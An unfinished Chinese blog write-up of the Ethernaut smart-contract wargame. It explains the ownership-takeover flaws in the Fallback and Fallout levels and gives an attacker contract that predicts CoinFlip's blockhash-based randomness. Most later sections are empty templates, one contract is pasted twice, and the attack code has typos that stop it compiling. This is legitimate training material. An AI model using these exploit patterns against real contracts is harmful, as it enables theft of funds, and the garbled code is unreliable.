---
layout:     post
title:      Ethernaut靶场
subtitle:   解题以及心得
date:       2023-11-07
author:     PZQ
header-img: img/post-bg-debug.png
catalog: true
tags:
    - Ethernaut靶场
    - 心得体会
---

# 1.Fallback
### 下面是代码部分
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {

  mapping(address => uint) public contributions;
  address public owner;

  constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
  }

  modifier onlyOwner {
        require(
            msg.sender == owner,
            "caller is not the owner"
        );
        _;
    }

  function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if(contributions[msg.sender] > contributions[owner]) {
      owner = msg.sender;
    }
  }
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Fallback {

  mapping(address => uint) public contributions;
  address public owner;

  constructor() {
    owner = msg.sender;
    contributions[msg.sender] = 1000 * (1 ether);
  }

  modifier onlyOwner {
        require(
            msg.sender == owner,
            "caller is not the owner"
        );
        _;
    }

  function contribute() public payable {
    require(msg.value < 0.001 ether);
    contributions[msg.sender] += msg.value;
    if(contributions[msg.sender] > contributions[owner]) {
      owner = msg.sender;
    }
  }
function getContribution() public view returns (uint) {
    return contributions[msg.sender];
  }

  function withdraw() public onlyOwner {
    payable(owner).transfer(address(this).balance);
  }

  receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
  }
}


```
 这道题的目标是获取合约的所有权，然后将余额减少到0
 这道题的关键就在于这句代码
```solidity
receive() external payable {
    require(msg.value > 0 && contributions[msg.sender] > 0);
    owner = msg.sender;
  }
```
去判断当前调用者的贡献是否大于0，如果大于0，则执行owner = msg.sender,这样就可以去修改合约的拥有者了
### 解题步骤
1.调用contribute函数  
2.利用Transact调用receive修改owner  
3.调用withdraw进行取款  
### 心得体会
1.做题步骤：这是我第一次做题，最大的感受就是迷茫，当看到代码和要求的时候可以说
***


# 2.Fallout
**代码部分**
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0;

import 'openzeppelin-contracts-06/math/SafeMath.sol';

contract Fallout {
  
  using SafeMath for uint256;
  mapping (address => uint) allocations;
  address payable public owner;


  /* constructor */
  function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
  }

  modifier onlyOwner {
	        require(
	            msg.sender == owner,
	            "caller is not the owner"
	        );
	        _;
	    }

  function allocate() public payable {
    allocations[msg.sender] = allocations[msg.sender].add(msg.value);
  }
  function sendAllocation(address payable allocator) public {
    require(allocations[allocator] > 0);
    allocator.transfer(allocations[allocator]);
  }

  function collectAllocations() public onlyOwner {
    msg.sender.transfer(address(this).balance);
  }

  function allocatorBalance(address allocator) public view returns (uint) {
    return allocations[allocator];
  }
}
```
## 解题思路和步骤
题目要求：获得合约的所有权
**解题关键**
```solidity
function Fal1out() public payable {
    owner = msg.sender;
    allocations[owner] = msg.value;
  }
```
这个合约的名字为Fallout，这个函数的名字为Fal1out，很像是一个构造函数，所以我们可以通过调用这个函数来实现我们的目标
1.写一个接口，
```solidity
progma solidity ^0.8;
interface Fallout {
    function owner() external view returns(address);
    function Fal1out() external payable;
}
```
### 心得
1.关于0.6版本和0.8版本的构造函数的写法区别
0.8版本
```solidity
contract Foo{
    constructor(){
}
```
0.6版本
```solidity
contract Foo{
    function Foo(){} //构造函数与合约名字相同
}
```
   
***

# 3.Coin Filp
**代码部分**
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract CoinFlip {

  uint256 public consecutiveWins;
  uint256 lastHash;
  uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

  constructor() {
    consecutiveWins = 0;
  }

  function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));

    if (lastHash == blockValue) {
      revert();
    }

    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;

    if (side == _guess) {
      consecutiveWins++;
      return true;
    } else {
      consecutiveWins = 0;
      return false;
    }
  }
}
```
### 解题思路以及步骤
目标是连续十次猜出正确结果
**解题关键**
1.创建一个Hack合约
```solidity
contract Hack{
	CoinFile private immutable target;
        uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
	constructor(address _target) {
		target = CoinFlip(_target);
		
	}
	function flip() external {
		bool guess = _guess;
		require( target.flie(guess),"guess failed");
	}
	function _guess() private view returns(bool){
		uint256 blockValue = uint256(blockhash(block.number - 1));
		uint256 coinFlip = blockValue / FACTOR;
                bool side = coinFlip == 1 ? true : false;
		return side;
	
	}
}

```
这个合约的名字为Fallout，这个函数的名字为Fal1out，很像是一个构造函数，所以我们可以通过调用这个函数来实现我们的目标

### 心得

2.
***

# 4.Telephone
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 5.Token
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 6.Delegation
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 7.Force
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 8.Vault
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 9.King
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 10.Re-entrancy
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 11.Elevator
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 12.Privacy
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***

# 13.Gatekeeper One
**代码部分**
```solidity
``
### 解题思路以及步骤
**解题关键**
```solidity
```
### 心得
***
